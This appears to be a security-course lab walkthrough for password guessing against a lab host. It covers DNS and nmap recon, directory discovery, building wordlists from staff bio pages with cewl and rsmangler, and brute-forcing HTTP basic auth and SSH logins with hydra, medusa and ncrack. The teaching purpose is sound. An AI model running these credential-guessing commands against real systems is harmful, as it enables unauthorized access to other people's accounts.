
## Scenario

Target: `10.0.5.21` has a listing of bios that can be used for information gathering. Successfully accessing hidden resources and login credentials is the goal.

---

## Deliverable 1: NSLookup

### Objective
Use DNS to determine the hostname of target system 10.0.5.21

### Commands
```bash
# Using nslookup with shire DNS server
nslookup 10.0.5.21 10.0.5.2

# Alternative: Using dig
dig -x 10.0.5.21 @10.0.5.2

# Alternative: Using host
host 10.0.5.21 10.0.5.2
```

### Deliverable
Screenshot showing the lookup command and reported hostname.

---

## Deliverable 2: Service Enumeration

### Objective
Scan target to identify listening TCP services and their versions

### Commands
```bash
# Comprehensive service and version scan
nmap -sV -sC 10.0.5.21

# Alternative: More aggressive scan
nmap -sV -sC -p- 10.0.5.21

# Alternative: Specific common ports with version detection
nmap -sV -p 21,22,23,25,80,443,3306,8080 10.0.5.21
```

### Deliverable
Screenshot of command and results showing services and versions.

---

## Deliverable 3: Directory Discovery

### Objective
Use dirb to discover hidden directories on the webserver

### Commands
```bash
# Basic dirb scan with recursion turned off
dirb http://10.0.5.21 -r

# With specific wordlist
dirb http://10.0.5.21 /usr/share/wordlists/dirb/common.txt -r

# Alternative: Using gobuster
gobuster dir -u http://10.0.5.21 -w /usr/share/wordlists/dirb/common.txt

# Alternative: Using dirbuster (GUI)
dirbuster
```

### Deliverable
Screenshot of discovered secret/hidden directories.

---

## Deliverable 4: Protected Directory Access

### Objective
Access a protected directory to trigger authentication prompt

### Commands
```bash
# Using curl to access protected directory
curl http://10.0.5.21/[protected_directory]/

# Using wget
wget http://10.0.5.21/[protected_directory]/

# Or simply use a web browser
firefox http://10.0.5.21/[protected_directory]/
```

### Deliverable
Screenshot showing authentication prompt when accessing protected directory.

---

## Wordlist Creation with CEWL

### Objective
Create custom wordlists from bio pages for Frodo, Pippin, Bilbo, and Samwise

### Commands
```bash
# Create custom wordlist for each staff member
# Adjust depth (-d) to capture full biography

# For Frodo
cewl http://10.0.5.21/bios/frodo -d 2 -w frodo_wordlist.txt

# For Pippin
cewl http://10.0.5.21/bios/pippin -d 2 -w pippin_wordlist.txt

# For Bilbo
cewl http://10.0.5.21/bios/bilbo -d 2 -w bilbo_wordlist.txt

# For Samwise
cewl http://10.0.5.21/bios/samwise -d 2 -w samwise_wordlist.txt

# Additional useful flags
# -m [length]     : Minimum word length
# -x [length]     : Maximum word length
# --with-numbers  : Include words with numbers
# -o              : Overwrite existing file

# Example with more options
cewl http://10.0.5.21/bios/frodo -d 3 -m 5 -w frodo_wordlist.txt
```

### Manual Cleanup
```bash
# View wordlist
cat frodo_wordlist.txt

# Edit to remove common words (the, and, is, from, etc.)
nano frodo_wordlist.txt

# Count words in list
wc -l frodo_wordlist.txt

# Sort and remove duplicates
sort frodo_wordlist.txt | uniq > frodo_clean.txt
```

---

## Wordlist Mangling with rsmangler

### Objective
Create password variants from wordlists using rsmangler

### Commands
```bash
# Basic rsmangler usage with constraints
rsmangler --file frodo_clean.txt --min 9 --max 12 --output frodo_mangled.txt

# For all staff members
rsmangler --file frodo_clean.txt --min 9 --max 12 --output frodo_mangled.txt
rsmangler --file pippin_clean.txt --min 9 --max 12 --output pippin_mangled.txt
rsmangler --file bilbo_clean.txt --min 9 --max 12 --output bilbo_mangled.txt
rsmangler --file samwise_clean.txt --min 9 --max 12 --output samwise_mangled.txt

# Check line count (should be under 1,500)
wc -l frodo_mangled.txt
wc -l pippin_mangled.txt
wc -l bilbo_mangled.txt
wc -l samwise_mangled.txt

# Important: Ensure wordlist has newline at end
echo "" >> frodo_clean.txt

# Additional rsmangler options:
# --max [number]        : Maximum word length
# --min [number]        : Minimum word length  
# --perms              : Permutate all the words
# --double             : Double words
# --reverse            : Reverse the word
# --leet               : l33t speak the word
# --full-leet          : All possible l33t combinations
# --capital            : Capitalize words
# --upper              : Uppercase words
# --lower              : Lowercase words
# --swap               : Swap case
# --ed                 : Add ed to the end
# --ing                : Add ing to the end
# --common             : Add common suffixes
# --pna                : Add phone number area codes
# --pnb                : Add phone number blocks
# --years              : Add years 1990-2020
```

---

## Deliverable 5: HTTP Password Cracking

### Objective
Crack HTTP basic auth passwords for at least 3 staff members (frodo, pippin, bilbo, samwise)

### Important Notes
- Usernames are first names only: `samwise`, `pippin`, `bilbo`, `frodo`
- Directory must end with `/` to avoid false positives
- Validate all successful attempts in browser

### Commands Using Hydra
```bash
# Basic hydra syntax for HTTP basic auth
hydra -l [username] -P [password_file] 10.0.5.21 http-get [/protected_directory/]

# Example for frodo
hydra -l frodo -P frodo_mangled.txt 10.0.5.21 http-get /secret/

# For all staff members
hydra -l frodo -P frodo_mangled.txt 10.0.5.21 http-get /secret/
hydra -l pippin -P pippin_mangled.txt 10.0.5.21 http-get /secret/
hydra -l bilbo -P bilbo_mangled.txt 10.0.5.21 http-get /secret/
hydra -l samwise -P samwise_mangled.txt 10.0.5.21 http-get /secret/

# Additional useful hydra flags
# -t [number]     : Number of parallel tasks (default 16)
# -V or -vV       : Verbose output
# -f              : Exit after first valid password
# -o [file]       : Write found credentials to file

# Example with verbose output
hydra -l frodo -P frodo_mangled.txt -V 10.0.5.21 http-get /secret/
```

### Commands Using Medusa
```bash
# Basic medusa syntax
medusa -h 10.0.5.21 -u [username] -P [password_file] -M http -m DIR:/secret/

# Example for frodo
medusa -h 10.0.5.21 -u frodo -P frodo_mangled.txt -M http -m DIR:/secret/

# With options
medusa -h 10.0.5.21 -u frodo -P frodo_mangled.txt -M http -m DIR:/secret/ -f -v 6

# Flags:
# -f : Stop after first valid password
# -v : Verbose level (0-6)
```

### Commands Using Ncrack
```bash
# Basic ncrack syntax
ncrack -U [username_file] -P [password_file] http://10.0.5.21/secret/

# With single username
echo "frodo" > username.txt
ncrack -U username.txt -P frodo_mangled.txt http://10.0.5.21/secret/

# Alternative single-user syntax
ncrack -u frodo -P frodo_mangled.txt http://10.0.5.21/secret/
```

### Validation
```bash
# Test successful credentials in browser
firefox http://10.0.5.21/secret/

# Or using curl
curl -u frodo:[found_password] http://10.0.5.21/secret/
```

### Deliverable
Screenshots showing:
- Tool execution command
- Successful password discovery
- Browser validation for at least 3 staff members

---

## Deliverable 6: SSH Password Cracking

### Objective
Crack SSH passwords for at least 3 staff members

### Important Notes
- SSH usernames format: `first.lastname` (e.g., `frodo.baggins`, `bilbo.baggins`, `samwise.gamgee`)
- Pippin is excluded (nickname, not first name)

### Commands Using Hydra
```bash
# Basic SSH brute force
hydra -l [username] -P [password_file] ssh://10.0.5.21

# Examples for each staff member
hydra -l frodo.baggins -P frodo_mangled.txt ssh://10.0.5.21
hydra -l bilbo.baggins -P bilbo_mangled.txt ssh://10.0.5.21
hydra -l samwise.gamgee -P samwise_mangled.txt ssh://10.0.5.21

# With verbose output and task limit
hydra -l frodo.baggins -P frodo_mangled.txt -t 4 -V ssh://10.0.5.21

# Save results to file
hydra -l frodo.baggins -P frodo_mangled.txt -o ssh_results.txt ssh://10.0.5.21

# Useful flags for SSH
# -t 4          : Use 4 parallel tasks (SSH is sensitive to high parallelism)
# -V            : Verbose mode
# -f            : Exit when password found
# -s [port]     : Specify SSH port if not 22
```

### Commands Using Medusa
```bash
# Basic SSH syntax
medusa -h 10.0.5.21 -u [username] -P [password_file] -M ssh

# Examples
medusa -h 10.0.5.21 -u frodo.baggins -P frodo_mangled.txt -M ssh
medusa -h 10.0.5.21 -u bilbo.baggins -P bilbo_mangled.txt -M ssh
medusa -h 10.0.5.21 -u samwise.gamgee -P samwise_mangled.txt -M ssh

# With options
medusa -h 10.0.5.21 -u frodo.baggins -P frodo_mangled.txt -M ssh -t 4 -f -v 4

# Flags:
# -t 4 : 4 parallel connections
# -f   : Stop on first valid password
# -v 4 : Verbosity level 4
```

### Commands Using Ncrack
```bash
# Basic SSH syntax
ncrack -u [username] -P [password_file] ssh://10.0.5.21

# Examples
ncrack -u frodo.baggins -P frodo_mangled.txt ssh://10.0.5.21
ncrack -u bilbo.baggins -P bilbo_mangled.txt ssh://10.0.5.21
ncrack -u samwise.gamgee -P samwise_mangled.txt ssh://10.0.5.21

# With connection limits
ncrack -u frodo.baggins -P frodo_mangled.txt -g cl=4 ssh://10.0.5.21
```

### Validation
```bash
# Test SSH access with discovered credentials
ssh frodo.baggins@10.0.5.21

# Or with password inline (for testing)
sshpass -p '[found_password]' ssh frodo.baggins@10.0.5.21
```

### Deliverable
Screenshots showing successful SSH password discovery for at least 3 accounts.

---

## Deliverable 7: Journal Page

### Requirements
Create a content page covering:

1. **Notes on CEWL**
   - Command syntax used
   - Depth settings
   - Any issues encountered
   - Tips for effective wordlist generation

2. **Notes on rsmangler**
   - Parameters used (--min, --max, etc.)
   - Resulting wordlist sizes
   - Effectiveness of different options

3. **Issues and Resolutions**
   - Any problems encountered
   - How they were solved
   - Workarounds used

4. **Password Cracking Tool Notes**
   - Tool chosen (Hydra/Medusa/Ncrack)
   - Why chosen
   - Command syntax
   - Success rate
   - Tips and tricks

### Example Journal Structure
```markdown
# Lab 5.1: Password Guessing Techniques

## CEWL Usage
- Command: `cewl http://10.0.5.21/bios/frodo -d 2 -w frodo_wordlist.txt`
- Depth setting of 2 captured full bio
- Generated ~150 words initially
- [Additional notes]

## rsmangler Configuration
- Command: `rsmangler --file frodo_clean.txt --min 9 --max 12 --output frodo_mangled.txt`
- Input: 35 words
- Output: 1,247 passwords
- [Additional notes]

## Tool Selection: Hydra
- Chose Hydra for reliability and speed
- HTTP: `hydra -l frodo -P frodo_mangled.txt 10.0.5.21 http-get /secret/`
- SSH: `hydra -l frodo.baggins -P frodo_mangled.txt ssh://10.0.5.21`
- [Success rates and observations]

## Issues Encountered
- CEWL depth issue: [description and solution]
- Hydra false positives: [solution - add trailing slash]
- [Other issues]

## Discovered Credentials
[Keep these secure for future use]
```

### Deliverable
Link to journal page.

---

## Deliverable 8: Reflection

### Questions to Answer

1. **Are your own passwords guessable?**
   - Consider if they could be found in wordlists
   - Could they be derived from personal information?

2. **Are they repeated over multiple systems and services?**
   - Password reuse assessment
   - Risk implications

3. **Are they included in lists such as rockyou?**
   - Check against common password databases
   - Consider breach exposure

4. **How can you improve your password tradecraft?**
   - Password manager usage
   - Passphrase strategies
   - Multi-factor authentication

5. **What are you doing right?**
   - Current good practices
   - Strengths in password hygiene

### Testing Your Own Passwords
```bash
# Check if password exists in rockyou wordlist
grep -i "yourpassword" /usr/share/wordlists/rockyou.txt

# Check password strength (use a tool)
# DO NOT use your actual passwords on online tools!

# Offline password strength check
echo "testpassword" | pwscore

# Generate secure passwords
pwgen 16 1
# or
openssl rand -base64 16
```

### Deliverable
Written reflection answering the above questions (link if on public wiki, or submit directly if private).

---

## Additional Tools and Commands

### General Reconnaissance
```bash
# Full network scan
nmap -p- -T4 10.0.5.21

# OS detection
sudo nmap -O 10.0.5.21

# Banner grabbing
nc 10.0.5.21 80
HEAD / HTTP/1.0

# Nikto web scanner
nikto -h http://10.0.5.21
```

### Wordlist Management
```bash
# Combine multiple wordlists
cat file1.txt file2.txt > combined.txt

# Remove duplicates
sort combined.txt | uniq > unique.txt

# Extract words of specific length
awk 'length($0) >= 9 && length($0) <= 12' wordlist.txt > filtered.txt

# Convert to lowercase
tr '[:upper:]' '[:lower:]' < wordlist.txt > lowercase.txt

# Remove empty lines
sed '/^$/d' wordlist.txt > clean.txt
```

### Password Analysis
```bash
# Count passwords by length
awk '{print length}' wordlist.txt | sort -n | uniq -c

# Show passwords starting with capital
grep '^[A-Z]' wordlist.txt

# Show passwords ending with numbers
grep '[0-9]$' wordlist.txt
```

---

## Summary of All Deliverables

1. ✅ Screenshot of DNS lookup showing hostname
2. ✅ Screenshot of service scan (nmap) showing ports and versions
3. ✅ Screenshot of dirb results showing hidden directories
4. ✅ Screenshot of authentication prompt on protected directory
5. ✅ Screenshots of HTTP password cracking (3+ staff members with validation)
6. ✅ Screenshots of SSH password cracking (3+ staff members)
7. ✅ Link to journal page with comprehensive notes
8. ✅ Reflection on personal password security

---

## Important Reminders

⚠️ **Critical Points:**
- Always end HTTP directory paths with `/` in Hydra to avoid false positives
- Validate ALL successful HTTP passwords in browser before submitting
- Keep notes on discovered credentials for future lab use
- Username formats differ between HTTP (firstname) and SSH (firstname.lastname)
- Wordlists should have trailing newline for rsmangler
- Target wordlist size: under 1,500 entries

📝 **Best Practices:**
- Document all commands used
- Save all wordlists created
- Record all successful credentials securely
- Take detailed notes for journal
- Screenshot everything as you go
- Test in browser before claiming success

---

## Quick Reference Card

```bash
# DNS Lookup
nslookup 10.0.5.21 10.0.5.2

# Port Scan
nmap -sV -sC 10.0.5.21

# Directory Discovery
dirb http://10.0.5.21 -r

# Create Wordlist
cewl http://10.0.5.21/bios/frodo -d 2 -w frodo.txt

# Mangle Wordlist
rsmangler --file frodo.txt --min 9 --max 12 --output frodo_mangled.txt

# HTTP Password Attack
hydra -l frodo -P frodo_mangled.txt 10.0.5.21 http-get /secret/

# SSH Password Attack
hydra -l frodo.baggins -P frodo_mangled.txt ssh://10.0.5.21

# Validate HTTP
curl -u frodo:password http://10.0.5.21/secret/

# Validate SSH
ssh frodo.baggins@10.0.5.21
```

---
